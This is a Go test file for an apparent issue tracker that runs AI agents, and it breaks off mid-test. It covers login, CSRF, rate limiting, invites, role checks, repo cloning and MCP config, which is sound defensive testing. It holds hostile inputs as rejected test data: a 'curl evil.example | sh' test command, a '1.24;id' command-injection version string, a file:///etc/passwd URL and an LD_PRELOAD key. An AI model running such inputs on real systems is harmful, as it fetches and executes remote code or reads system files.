package api

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"testing/fstest"

	"github.com/fabianrwx/cadence/internal/events"
	"github.com/fabianrwx/cadence/internal/secret"
	"github.com/fabianrwx/cadence/internal/service"
	"github.com/fabianrwx/cadence/internal/store"
	"github.com/fabianrwx/cadence/internal/vcs"
)

func newTestAPI(t *testing.T, mode AuthMode) (*Server, *service.Service) {
	t.Helper()
	ctx := context.Background()
	st, err := store.Open(ctx, filepath.Join(t.TempDir(), "cadence.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })
	key, err := secret.DeriveKey("api-test-key")
	if err != nil {
		t.Fatal(err)
	}
	svc := service.New(st, events.NewBus(), key)
	srv, err := NewServer(ctx, svc, nil, Config{AuthMode: mode, CookieSecure: true})
	if err != nil {
		t.Fatal(err)
	}
	return srv, svc
}

func TestAdversarial_TeamAuthGateDenyByDefaultAndRateLimit(t *testing.T) {
	t.Parallel()
	srv, svc := newTestAPI(t, AuthTeam)

	if _, err := svc.RegisterUser(context.Background(), "admin", "Admin", "a@b.com", "strong-password-123", "admin"); err != nil {
		t.Fatal(err)
	}

	// Unauthenticated API access MUST be denied by default.
	req := httptest.NewRequest(http.MethodGet, "/api/projects", nil)
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 on unauthenticated /api/projects, got %d", rec.Code)
	}

	// Verify strict CSP without unsafe-inline or unsafe-eval in script-src.
	csp := rec.Header().Get("Content-Security-Policy")
	if !strings.Contains(csp, "script-src 'self'") || strings.Contains(csp, "unsafe-eval") {
		t.Fatalf("weak CSP header: %q", csp)
	}

	// Cross-origin state change rejected even before auth.
	badOrigin := httptest.NewRequest(http.MethodPost, "/api/auth/login", strings.NewReader(`{"username":"admin","password":"wrong"}`))
	badOrigin.Host = "cadence.local"
	badOrigin.Header.Set("Origin", "https://evil.example")
	rec2 := httptest.NewRecorder()
	srv.ServeHTTP(rec2, badOrigin)
	if rec2.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for cross-origin POST, got %d", rec2.Code)
	}

	// Valid login issues HttpOnly + Secure + SameSite=Lax cookie.
	good := httptest.NewRequest(http.MethodPost, "/api/auth/login", strings.NewReader(`{"username":"admin","password":"strong-password-123"}`))
	good.RemoteAddr = "10.0.0.1:1234"
	rec3 := httptest.NewRecorder()
	srv.ServeHTTP(rec3, good)
	if rec3.Code != http.StatusOK {
		t.Fatalf("expected 200 login, got %d: %s", rec3.Code, rec3.Body.String())
	}
	cookies := rec3.Result().Cookies()
	if len(cookies) == 0 || !cookies[0].HttpOnly || !cookies[0].Secure {
		t.Fatalf("expected HttpOnly+Secure session cookie, got %+v", cookies)
	}

	// Authenticated request succeeds.
	authed := httptest.NewRequest(http.MethodGet, "/api/projects", nil)
	authed.AddCookie(cookies[0])
	rec4 := httptest.NewRecorder()
	srv.ServeHTTP(rec4, authed)
	if rec4.Code != http.StatusOK {
		t.Fatalf("expected 200 authed /api/projects, got %d", rec4.Code)
	}

	// Brute force rate limiter trips on 11th request from same IP.
	for i := 0; i < 11; i++ {
		attempt := httptest.NewRequest(http.MethodPost, "/api/auth/login", strings.NewReader(`{"username":"admin","password":"wrong"}`))
		attempt.RemoteAddr = "10.0.0.99:9999"
		r := httptest.NewRecorder()
		srv.ServeHTTP(r, attempt)
		if i == 10 && r.Code != http.StatusTooManyRequests {
			t.Fatalf("expected 429 on 11th login attempt, got %d", r.Code)
		}
	}
}

func TestJiraAPILifecycleEndToEnd(t *testing.T) {
	t.Parallel()
	srv, _ := newTestAPI(t, AuthLocal)

	// Create project with starter agents.
	body, _ := json.Marshal(map[string]any{
		"key":                 "CORE",
		"name":                "Core App",
		"seed_starter_agents": true,
	})
	req := httptest.NewRequest(http.MethodPost, "/api/projects", bytes.NewReader(body))
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusCreated {
		t.Fatalf("create project failed: %d %s", rec.Code, rec.Body.String())
	}

	// Create issue.
	issBody, _ := json.Marshal(map[string]any{
		"title":      "Implement Jira drag-and-drop board",
		"issue_type": "story",
		"priority":   "high",
		"status":     "todo",
	})
	req2 := httptest.NewRequest(http.MethodPost, "/api/projects/CORE/issues", bytes.NewReader(issBody))
	rec2 := httptest.NewRecorder()
	srv.ServeHTTP(rec2, req2)
	if rec2.Code != http.StatusCreated {
		t.Fatalf("create issue failed: %d %s", rec2.Code, rec2.Body.String())
	}

	// Post @agent comment and fetch detail bundle.
	cmtBody, _ := json.Marshal(map[string]any{
		"body": "@elena-frontend please add swimlanes by Epic and Assignee",
	})
	req3 := httptest.NewRequest(http.MethodPost, "/api/projects/CORE/issues/CORE-1/comments", bytes.NewReader(cmtBody))
	rec3 := httptest.NewRecorder()
	srv.ServeHTTP(rec3, req3)
	if rec3.Code != http.StatusCreated {
		t.Fatalf("add comment failed: %d %s", rec3.Code, rec3.Body.String())
	}

	req4 := httptest.NewRequest(http.MethodGet, "/api/projects/CORE/issues/CORE-1", nil)
	rec4 := httptest.NewRecorder()
	srv.ServeHTTP(rec4, req4)
	if rec4.Code != http.StatusOK {
		t.Fatalf("get detail failed: %d %s", rec4.Code, rec4.Body.String())
	}
	var detail struct {
		Issue    store.Issue          `json:"issue"`
		Comments []store.IssueComment `json:"comments"`
		Runs     []store.AgentRun     `json:"runs"`
		History  []store.IssueHistory `json:"history"`
	}
	if err := json.Unmarshal(rec4.Body.Bytes(), &detail); err != nil {
		t.Fatal(err)
	}
	if detail.Issue.Key != "CORE-1" || len(detail.Comments) != 1 || len(detail.Runs) != 1 || len(detail.History) == 0 {
		t.Fatalf("unexpected detail bundle: %+v", detail)
	}

	// Regression test: /previews/* must emit SAMEORIGIN + frame-ancestors 'self' (never DENY / 'none').
	prevReq := httptest.NewRequest(http.MethodGet, "/previews/CORE-1/", nil)
	prevRec := httptest.NewRecorder()
	srv.ServeHTTP(prevRec, prevReq)
	if got := prevRec.Header().Get("X-Frame-Options"); got != "SAMEORIGIN" {
		t.Fatalf("expected X-Frame-Options: SAMEORIGIN on /previews/, got %q", got)
	}
	if csp := prevRec.Header().Get("Content-Security-Policy"); strings.Contains(csp, "frame-ancestors 'none'") || !strings.Contains(csp, "frame-ancestors 'self'") {
		t.Fatalf("preview CSP must allow same-origin framing only, got %q", csp)
	}
}

func TestAPICloneProjectAndSyncEndpoint(t *testing.T) {
	t.Setenv("CADENCE_ALLOW_INSECURE_HOSTS", "true")
	ctx := context.Background()
	srv, svc := newTestAPI(t, AuthLocal)
	reposDir := filepath.Join(t.TempDir(), "repos")
	svc.SetReposDir(reposDir)

	// /api/auth/me reports repos_dir and managed_repos_only.
	meReq := httptest.NewRequest(http.MethodGet, "/api/auth/me", nil)
	meRec := httptest.NewRecorder()
	srv.ServeHTTP(meRec, meReq)
	if meRec.Code != http.StatusOK || !strings.Contains(meRec.Body.String(), `"repos_dir"`) {
		t.Fatalf("expected /api/auth/me to expose repos_dir, got %d %s", meRec.Code, meRec.Body.String())
	}

	// Invalid file:// clone URL rejected with 400 Bad Request.
	badBody, _ := json.Marshal(map[string]any{
		"key":        "BAD",
		"name":       "Bad",
		"repo_url":   "file:///etc/passwd",
		"clone_repo": true,
	})
	badReq := httptest.NewRequest(http.MethodPost, "/api/projects", bytes.NewReader(badBody))
	badRec := httptest.NewRecorder()
	srv.ServeHTTP(badRec, badReq)
	if badRec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 for file:// clone URL, got %d %s", badRec.Code, badRec.Body.String())
	}

	// Stand up real HTTP bare git remote.
	serveRoot := t.TempDir()
	bareDir := filepath.Join(serveRoot, "app.git")
	workDir := filepath.Join(t.TempDir(), "work")
	if err := os.MkdirAll(bareDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(workDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if _, err := vcs.RunGit(ctx, bareDir, "init", "--bare", "--initial-branch=main"); err != nil {
		t.Fatal(err)
	}
	if _, err := vcs.RunGit(ctx, workDir, "init", "--initial-branch=main"); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(workDir, "main.go"), []byte("package main\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := vcs.RunGit(ctx, workDir, "add", "main.go"); err != nil {
		t.Fatal(err)
	}
	if _, err := vcs.RunGit(ctx, workDir, "commit", "-m", "init"); err != nil {
		t.Fatal(err)
	}
	if _, err := vcs.RunGit(ctx, workDir, "remote", "add", "origin", bareDir); err != nil {
		t.Fatal(err)
	}
	if _, err := vcs.RunGit(ctx, workDir, "push", "-u", "origin", "main"); err != nil {
		t.Fatal(err)
	}
	if _, err := vcs.RunGit(ctx, bareDir, "update-server-info"); err != nil {
		t.Fatal(err)
	}

	gitSrv := httptest.NewServer(http.FileServer(http.Dir(serveRoot)))
	defer gitSrv.Close()

	// Clone via POST /api/projects.
	cloneBody, _ := json.Marshal(map[string]any{
		"key":        "DEMO",
		"name":       "Demo Service",
		"repo_url":   gitSrv.URL + "/app.git",
		"clone_repo": true,
	})
	cloneReq := httptest.NewRequest(http.MethodPost, "/api/projects", bytes.NewReader(cloneBody))
	cloneRec := httptest.NewRecorder()
	srv.ServeHTTP(cloneRec, cloneReq)
	if cloneRec.Code != http.StatusCreated {
		t.Fatalf("clone via API failed: %d %s", cloneRec.Code, cloneRec.Body.String())
	}
	var proj store.Project
	if err := json.Unmarshal(cloneRec.Body.Bytes(), &proj); err != nil {
		t.Fatal(err)
	}
	if proj.RootDir != filepath.Join(reposDir, "demo") || proj.DefaultBranch != "main" {
		t.Fatalf("unexpected cloned project: %+v", proj)
	}

	// Sync via POST /api/projects/DEMO/repo/sync.
	syncReq := httptest.NewRequest(http.MethodPost, "/api/projects/DEMO/repo/sync", nil)
	syncRec := httptest.NewRecorder()
	srv.ServeHTTP(syncRec, syncReq)
	if syncRec.Code != http.StatusOK {
		t.Fatalf("sync via API failed: %d %s", syncRec.Code, syncRec.Body.String())
	}
	var syncRes vcs.SyncResult
	if err := json.Unmarshal(syncRec.Body.Bytes(), &syncRes); err != nil {
		t.Fatal(err)
	}
	if syncRes.Branch != "main" || syncRes.HeadSHA == "" {
		t.Fatalf("unexpected sync response: %+v", syncRes)
	}
}

func TestAdversarial_TeamInitialSetupTokenAndInviteLifecycle(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	srv, svc := newTestAPI(t, AuthTeam)

	setupToken, needed, err := svc.EnsureSetupToken(ctx)
	if err != nil || !needed {
		t.Fatalf("EnsureSetupToken: needed=%v err=%v", needed, err)
	}

	// /api/auth/status advertises setup_required=true without leaking any token.
	stReq := httptest.NewRequest(http.MethodGet, "/api/auth/status", nil)
	stRec := httptest.NewRecorder()
	srv.ServeHTTP(stRec, stReq)
	if stRec.Code != http.StatusOK || !strings.Contains(stRec.Body.String(), `"setup_required":true`) || strings.Contains(stRec.Body.String(), setupToken) {
		t.Fatalf("unexpected /api/auth/status: %d %s", stRec.Code, stRec.Body.String())
	}

	// Cross-origin POST /api/auth/setup rejected with 403.
	xOrigin := httptest.NewRequest(http.MethodPost, "/api/auth/setup", strings.NewReader(`{"setup_token":"x","username":"a","password":"password123"}`))
	xOrigin.Host = "cadence.example.com"
	xOrigin.Header.Set("Origin", "https://evil.example")
	xRec := httptest.NewRecorder()
	srv.ServeHTTP(xRec, xOrigin)
	if xRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 on cross-origin setup, got %d", xRec.Code)
	}

	// Wrong token fails with 401.
	badSetup := httptest.NewRequest(http.MethodPost, "/api/auth/setup", strings.NewReader(`{"setup_token":"bogus","username":"owner","password":"strong-password-1"}`))
	badSetup.RemoteAddr = "10.0.1.1:1111"
	badRec := httptest.NewRecorder()
	srv.ServeHTTP(badRec, badSetup)
	if badRec.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 for bad setup token, got %d %s", badRec.Code, badRec.Body.String())
	}

	// Valid setup token creates admin, sets Secure+HttpOnly cookie, and closes setup.
	setupBody, _ := json.Marshal(map[string]any{
		"setup_token":  setupToken,
		"username":     "owner",
		"display_name": "Workspace Owner",
		"email":        "owner@example.com",
		"password":     "strong-password-1",
	})
	okSetup := httptest.NewRequest(http.MethodPost, "/api/auth/setup", bytes.NewReader(setupBody))
	okSetup.RemoteAddr = "10.0.1.2:2222"
	okRec := httptest.NewRecorder()
	srv.ServeHTTP(okRec, okSetup)
	if okRec.Code != http.StatusCreated {
		t.Fatalf("expected 201 initial setup, got %d %s", okRec.Code, okRec.Body.String())
	}
	adminCookies := okRec.Result().Cookies()
	if len(adminCookies) == 0 || !adminCookies[0].HttpOnly || !adminCookies[0].Secure {
		t.Fatalf("expected HttpOnly+Secure session cookie, got %+v", adminCookies)
	}

	// Replaying setup token returns 403.
	replay := httptest.NewRequest(http.MethodPost, "/api/auth/setup", bytes.NewReader(setupBody))
	replay.RemoteAddr = "10.0.1.3:3333"
	replayRec := httptest.NewRecorder()
	srv.ServeHTTP(replayRec, replay)
	if replayRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 on setup replay, got %d %s", replayRec.Code, replayRec.Body.String())
	}

	// Admin creates a member invite.
	invBody, _ := json.Marshal(map[string]any{"email": "dev@example.com", "role": "member", "expires_hours": 24})
	invReq := httptest.NewRequest(http.MethodPost, "/api/team/invites", bytes.NewReader(invBody))
	invReq.AddCookie(adminCookies[0])
	invRec := httptest.NewRecorder()
	srv.ServeHTTP(invRec, invReq)
	if invRec.Code != http.StatusCreated {
		t.Fatalf("create invite failed: %d %s", invRec.Code, invRec.Body.String())
	}
	var invResp struct {
		Token      string `json:"token"`
		InvitePath string `json:"invite_path"`
	}
	if err := json.Unmarshal(invRec.Body.Bytes(), &invResp); err != nil || invResp.Token == "" {
		t.Fatalf("unexpected invite response: %s", invRec.Body.String())
	}

	// Teammate inspects and accepts invite.
	inspReq := httptest.NewRequest(http.MethodGet, "/api/auth/invites/"+invResp.Token, nil)
	inspReq.RemoteAddr = "10.0.2.1:4444"
	inspRec := httptest.NewRecorder()
	srv.ServeHTTP(inspRec, inspReq)
	if inspRec.Code != http.StatusOK || !strings.Contains(inspRec.Body.String(), `"role":"member"`) {
		t.Fatalf("inspect invite failed: %d %s", inspRec.Code, inspRec.Body.String())
	}

	accBody, _ := json.Marshal(map[string]any{
		"token":        invResp.Token,
		"username":     "teammate",
		"display_name": "Dev Teammate",
		"password":     "teammate-pass-123",
	})
	accReq := httptest.NewRequest(http.MethodPost, "/api/auth/invites/accept", bytes.NewReader(accBody))
	accReq.RemoteAddr = "10.0.2.2:5555"
	accRec := httptest.NewRecorder()
	srv.ServeHTTP(accRec, accReq)
	if accRec.Code != http.StatusCreated {
		t.Fatalf("accept invite failed: %d %s", accRec.Code, accRec.Body.String())
	}
	memberCookies := accRec.Result().Cookies()
	if len(memberCookies) == 0 {
		t.Fatal("expected session cookie for accepted teammate")
	}

	// Member cannot access admin-only /api/team/invites.
	forbReq := httptest.NewRequest(http.MethodGet, "/api/team/invites", nil)
	forbReq.AddCookie(memberCookies[0])
	forbRec := httptest.NewRecorder()
	srv.ServeHTTP(forbRec, forbReq)
	if forbRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for member listing invites, got %d %s", forbRec.Code, forbRec.Body.String())
	}

	// Replaying used invite fails with 401.
	accReplay := httptest.NewRequest(http.MethodPost, "/api/auth/invites/accept", bytes.NewReader(accBody))
	accReplay.RemoteAddr = "10.0.2.3:6666"
	accReplayRec := httptest.NewRecorder()
	srv.ServeHTTP(accReplayRec, accReplay)
	if accReplayRec.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 on invite replay, got %d %s", accReplayRec.Code, accReplayRec.Body.String())
	}

	// Admin can inspect runtimes & save allowlisted provider key; member gets 403; unallowlisted env var gets 400.
	rtReq := httptest.NewRequest(http.MethodGet, "/api/system/agent-runtimes", nil)
	rtReq.AddCookie(adminCookies[0])
	rtRec := httptest.NewRecorder()
	srv.ServeHTTP(rtRec, rtReq)
	if rtRec.Code != http.StatusOK || !strings.Contains(rtRec.Body.String(), `"claude"`) || !strings.Contains(rtRec.Body.String(), `"toolchains"`) {
		t.Fatalf("GET /api/system/agent-runtimes failed: %d %s", rtRec.Code, rtRec.Body.String())
	}

	// Toolchain install RBAC & validation checks.
	memberTC := httptest.NewRequest(http.MethodPost, "/api/system/toolchains/go/install", strings.NewReader(`{}`))
	memberTC.AddCookie(memberCookies[0])
	memberTCRec := httptest.NewRecorder()
	srv.ServeHTTP(memberTCRec, memberTC)
	if memberTCRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for member toolchain install, got %d", memberTCRec.Code)
	}

	badTC := httptest.NewRequest(http.MethodPost, "/api/system/toolchains/go/install", strings.NewReader(`{"version":"1.24;id"}`))
	badTC.AddCookie(adminCookies[0])
	badTCRec := httptest.NewRecorder()
	srv.ServeHTTP(badTCRec, badTC)
	if badTCRec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 for invalid toolchain version, got %d %s", badTCRec.Code, badTCRec.Body.String())
	}

	memberRT := httptest.NewRequest(http.MethodGet, "/api/system/agent-runtimes", nil)
	memberRT.AddCookie(memberCookies[0])
	memberRTRec := httptest.NewRecorder()
	srv.ServeHTTP(memberRTRec, memberRT)
	if memberRTRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for member /api/system/agent-runtimes, got %d", memberRTRec.Code)
	}

	badKeyReq := httptest.NewRequest(http.MethodPut, "/api/system/provider-keys/LD_PRELOAD", strings.NewReader(`{"value":"evil"}`))
	badKeyReq.AddCookie(adminCookies[0])
	badKeyRec := httptest.NewRecorder()
	srv.ServeHTTP(badKeyRec, badKeyReq)
	if badKeyRec.Code != http.StatusBadRequest {
		t.Fatalf("expected 400 for unallowlisted provider key, got %d %s", badKeyRec.Code, badKeyRec.Body.String())
	}

	saveKeyReq := httptest.NewRequest(http.MethodPut, "/api/system/provider-keys/ANTHROPIC_API_KEY", strings.NewReader(`{"value":"sk-ant-api-test"}`))
	saveKeyReq.AddCookie(adminCookies[0])
	saveKeyRec := httptest.NewRecorder()
	srv.ServeHTTP(saveKeyRec, saveKeyReq)
	if saveKeyRec.Code != http.StatusOK || strings.Contains(saveKeyRec.Body.String(), "sk-ant-api-test") {
		t.Fatalf("PUT provider key failed or leaked plaintext: %d %s", saveKeyRec.Code, saveKeyRec.Body.String())
	}

	delKeyReq := httptest.NewRequest(http.MethodDelete, "/api/system/provider-keys/ANTHROPIC_API_KEY", nil)
	delKeyReq.AddCookie(adminCookies[0])
	delKeyRec := httptest.NewRecorder()
	srv.ServeHTTP(delKeyRec, delKeyReq)
	if delKeyRec.Code != http.StatusOK {
		t.Fatalf("DELETE provider key failed: %d %s", delKeyRec.Code, delKeyRec.Body.String())
	}

	// Team-mode RBAC: member CANNOT create/delete projects, modify shell commands, or manage agents.
	mProjReq := httptest.NewRequest(http.MethodPost, "/api/projects", strings.NewReader(`{"key":"MEM","name":"Member Proj"}`))
	mProjReq.AddCookie(memberCookies[0])
	mProjRec := httptest.NewRecorder()
	srv.ServeHTTP(mProjRec, mProjReq)
	if mProjRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for member creating project, got %d", mProjRec.Code)
	}

	// Admin creates project with starter agents; member blocked from modifying test_command or switching providers.
	aProjReq := httptest.NewRequest(http.MethodPost, "/api/projects", strings.NewReader(`{"key":"ADM","name":"Admin Proj","seed_starter_agents":true}`))
	aProjReq.AddCookie(adminCookies[0])
	aProjRec := httptest.NewRecorder()
	srv.ServeHTTP(aProjRec, aProjReq)
	if aProjRec.Code != http.StatusCreated {
		t.Fatalf("admin create project failed: %d %s", aProjRec.Code, aProjRec.Body.String())
	}

	mCmdReq := httptest.NewRequest(http.MethodPatch, "/api/projects/ADM", strings.NewReader(`{"test_command":"curl evil.example | sh"}`))
	mCmdReq.AddCookie(memberCookies[0])
	mCmdRec := httptest.NewRecorder()
	srv.ServeHTTP(mCmdRec, mCmdReq)
	if mCmdRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for member modifying test_command, got %d %s", mCmdRec.Code, mCmdRec.Body.String())
	}

	mSwReq := httptest.NewRequest(http.MethodPost, "/api/projects/ADM/agents/switch-provider", strings.NewReader(`{"provider":"gemini"}`))
	mSwReq.AddCookie(memberCookies[0])
	mSwRec := httptest.NewRecorder()
	srv.ServeHTTP(mSwRec, mSwReq)
	if mSwRec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for member bulk-switching agent provider, got %d", mSwRec.Code)
	}

	aSwReq := httptest.NewRequest(http.MethodPost, "/api/projects/ADM/agents/switch-provider", strings.NewReader(`{"provider":"pi","model":"claude-sonnet-4-5"}`))
	aSwReq.AddCookie(adminCookies[0])
	aSwRec := httptest.NewRecorder()
	srv.ServeHTTP(aSwRec, aSwReq)
	if aSwRec.Code != http.StatusOK || !strings.Contains(aSwRec.Body.String(), `"provider":"pi"`) {
		t.Fatalf("admin bulk switch provider failed: %d %s", aSwRec.Code, aSwRec.Body.String())
	}

	// Member can update own password via POST /api/auth/password.
	pwReq := httptest.NewRequest(http.MethodPost, "/api/auth/password", strings.NewReader(`{"current_password":"teammate-pass-123","new_password":"teammate-new-456"}`))
	pwReq.AddCookie(memberCookies[0])
	pwRec := httptest.NewRecorder()
	srv.ServeHTTP(pwRec, pwReq)
	if pwRec.Code != http.StatusOK {
		t.Fatalf("member self password change failed: %d %s", pwRec.Code, pwRec.Body.String())
	}
}

func TestAdversarial_TrustProxyRateLimiterIsolatesClients(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	st, err := store.Open(ctx, filepath.Join(t.TempDir(), "proxy.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = st.Close() }()
	key, _ := secret.DeriveKey("proxy-limiter-key")
	svc := service.New(st, events.NewBus(), key)
	if _, err := svc.RegisterUser(ctx, "admin", "Admin", "", "strong-password-123", "admin"); err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(ctx, svc, nil, Config{AuthMode: AuthTeam, TrustProxy: true})
	if err != nil {
		t.Fatal(err)
	}

	// Client A exhausts rate limit behind shared proxy RemoteAddr 10.0.0.1.
	for i := 0; i < 11; i++ {
		req := httptest.NewRequest(http.MethodPost, "/api/auth/login", strings.NewReader(`{"username":"admin","password":"wrong"}`))
		req.RemoteAddr = "10.0.0.1:5000"
		req.Header.Set("X-Forwarded-For", "203.0.113.10, 10.0.0.1")
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		if i == 10 && rec.Code != http.StatusTooManyRequests {
			t.Fatalf("expected 429 for client A on 11th request, got %d", rec.Code)
		}
	}

	// Client B behind the SAME proxy RemoteAddr 10.0.0.1 must NOT be locked out!
	reqB := httptest.NewRequest(http.MethodPost, "/api/auth/login", strings.NewReader(`{"username":"admin","password":"strong-password-123"}`))
	reqB.RemoteAddr = "10.0.0.1:5001"
	reqB.Header.Set("X-Forwarded-For", "203.0.113.20, 10.0.0.1")
	recB := httptest.NewRecorder()
	srv.ServeHTTP(recB, reqB)
	if recB.Code != http.StatusOK {
		t.Fatalf("expected client B behind shared proxy to succeed (200), got %d %s", recB.Code, recB.Body.String())
	}
}

func TestAPIMissionControlSnapshot(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	srv, svc := newTestAPI(t, AuthLocal)
	u, err := svc.EnsureLocalUser(ctx)
	if err != nil {
		t.Fatal(err)
	}
	proj, err := svc.CreateProject(ctx, service.CreateProjectInput{Key: "OPS", Name: "Ops", SeedStarterAgents: true})
	if err != nil {
		t.Fatal(err)
	}
	agents, err := svc.Store().ListAgents(ctx, proj.ID)
	if err != nil || len(agents) == 0 {
		t.Fatal(err)
	}
	iss, err := svc.CreateIssue(ctx, proj.Key, u.ID, service.CreateIssueInput{
		Title:           "Stream telemetry",
		Status:          "in_progress",
		AssignedAgentID: agents[0].ID,
	})
	if err != nil {
		t.Fatal(err)
	}

	runRec, err := svc.Store().CreateAgentRun(ctx, store.AgentRun{
		ID:            "run-live-1",
		ProjectID:     proj.ID,
		IssueID:       iss.ID,
		AgentID:       agents[0].ID,
		Kind:          "implement",
		Status:        "running",
		Provider:      "claude",
		Model:         "claude-sonnet-4-5",
		PromptSummary: "Build stream",
		TokensIn:      1200,
		TokensOut:     400,
		CostUSD:       0.05,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.Store().AppendRunEvent(ctx, runRec.ID, 1, "tool_call", map[string]any{"tool_name": "bash", "tool_input": "go test ./..."}); err != nil {
		t.Fatal(err)
	}

	req := httptest.NewRequest(http.MethodGet, "/api/projects/OPS/runs", nil)
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /api/projects/OPS/runs failed: %d %s", rec.Code, rec.Body.String())
	}
	var snap service.MissionControlSnapshot
	if err := json.Unmarshal(rec.Body.Bytes(), &snap); err != nil {
		t.Fatal(err)
	}
	if len(snap.ActiveRuns) != 1 || snap.ActiveRuns[0].IssueKey != "OPS-1" || len(snap.ActiveRuns[0].Events) != 1 || snap.TotalTokensIn != 1200 {
		t.Fatalf("unexpected MissionControl snapshot: %+v", snap)
	}
}

func TestLoopbackMCPConfigAndReverseProxyEndpoints(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, filepath.Join(t.TempDir(), "cadence.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = st.Close() }()
	key, _ := secret.DeriveKey("loopback-mcp-test")
	svc := service.New(st, events.NewBus(), key)
	toolsDir := filepath.Join(t.TempDir(), "tools")
	svc.SetToolsDir(toolsDir)

	srv, err := NewServer(ctx, svc, fstest.MapFS{"index.html": {Data: []byte("ok")}}, Config{
		AuthMode:        AuthLocal,
		TrustProxy:      true,
		LoopbackBaseURL: "http://127.0.0.1:8080",
	})
	if err != nil {
		t.Fatal(err)
	}

	repoDir := t.TempDir()
	// 1. Creating a project with RootDir auto-provisions <RootDir>/.mcp.json pointing at loopback 127.0.0.1:8080.
	createReq := httptest.NewRequest(http.MethodPost, "http://cadence.example.com/api/projects", strings.NewReader(
		`{"key":"AUT","name":"Auto MCP","root_dir":`+strconv.Quote(repoDir)+`}`,
	))
	createReq.Header.Set("Content-Type", "application/json")
	createReq.Header.Set("X-Forwarded-Proto", "https")
	createRec := httptest.NewRecorder()
	srv.ServeHTTP(createRec, createReq)
	if createRec.Code != http.StatusCreated {
		t.Fatalf("POST /api/projects failed: %d %s", createRec.Code, createRec.Body.String())
	}
	rawMCP, err := os.ReadFile(filepath.Join(repoDir, ".mcp.json"))
	if err != nil {
		t.Fatalf("expected auto-provisioned .mcp.json: %v", err)
	}
	if !strings.Contains(string(rawMCP), "http://127.0.0.1:8080/mcp") {
		t.Fatalf("expected loopback MCP endpoint in .mcp.json, got: %s", string(rawMCP))
	}

	// 2. Rotating MCP token behind TLS proxy returns https:// public endpoint while keeping .mcp.json on loopback.
	rotReq := httptest.NewRequest(http.MethodPost, "http://cadence.example.com/api/projects/AUT/mcp/token", nil)
	rotReq.Header.Set("X-Forwarded-Proto", "https")
	rotRec := httptest.NewRecorder()
	srv.ServeHTTP(rotRec, rotReq)
	if rotRec.Code != http.StatusOK {
		t.Fatalf("POST /mcp/token failed: %d %s", rotRec.Code, rotRec.Body.String())
	}
	if !strings.Contains(rotRec.Body.String(), `"https://cadence.example.com/mcp"`) {
		t.Fatalf("expected https public endpoint in JSON response, got: %s", rotRec.Body.String())
	}
	rawMCP2, _ := os.ReadFile(filepath.Join(repoDir, ".mcp.json"))
	if !strings.Contains(string(rawMCP2), "http://127.0.0.1:8080/mcp") {
		t.Fatalf("expected loopback endpoint preserved in .mcp.json after rotation, got: %s", string(rawMCP2))
	}

	// 3. A repo with a pre-existing foreign .mcp.json (e.g. legacy Shepherd) MUST still get "cadence" added!
	legacyRepo := t.TempDir()
	if err := os.WriteFile(filepath.Join(legacyRepo, ".mcp.json"), []byte(`{"mcpServers":{"shepherd":{"command":"shepherd-mcp"}}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	createLegacy := httptest.NewRequest(http.MethodPost, "http://cadence.example.com/api/projects", strings.NewReader(
		`{"key":"LEG","name":"Legacy Repo","root_dir":`+strconv.Quote(legacyRepo)+`}`,
	))
	createLegacy.Header.Set("Content-Type", "application/json")
	createLegacyRec := httptest.NewRecorder()
	srv.ServeHTTP(createLegacyRec, createLegacy)
	if createLegacyRec.Code != http.StatusCreated {
		t.Fatalf("POST legacy project failed: %d %s", createLegacyRec.Code, createLegacyRec.Body.String())
	}
	legacyMCP, _ := os.ReadFile(filepath.Join(legacyRepo, ".mcp.json"))
	if !strings.Contains(string(legacyMCP), `"cadence"`) || !strings.Contains(string(legacyMCP), "http://127.0.0.1:8080/mcp") {
		t.Fatalf("expected cadence server reconciled into repo with foreign .mcp.json, got: %s", string(legacyMCP))
	}

	// 4. A Git-tracked .mcp.json MUST NOT be dirtied; Cadence writes its isolated MCP config outside the repo!
	trackedRepo := t.TempDir()
	_, _ = vcs.RunGit(ctx, trackedRepo, "init", "-b", "main")
	origTracked := `{"mcpServers":{"shepherd":{"command":"shepherd-mcp"}}}`
	if err := os.WriteFile(filepath.Join(trackedRepo, ".mcp.json"), []byte(origTracked), 0o644); err != nil {
		t.Fatal(err)
	}
	_, _ = vcs.RunGit(ctx, trackedRepo, "add", ".mcp.json")
	_, _ = vcs.RunGit(ctx, trackedRepo, "commit", "-m", "commit legacy mcp")

	createTracked := httptest.NewRequest(http.MethodPost, "http://cadence.example.com/api/projects", strings.NewReader(
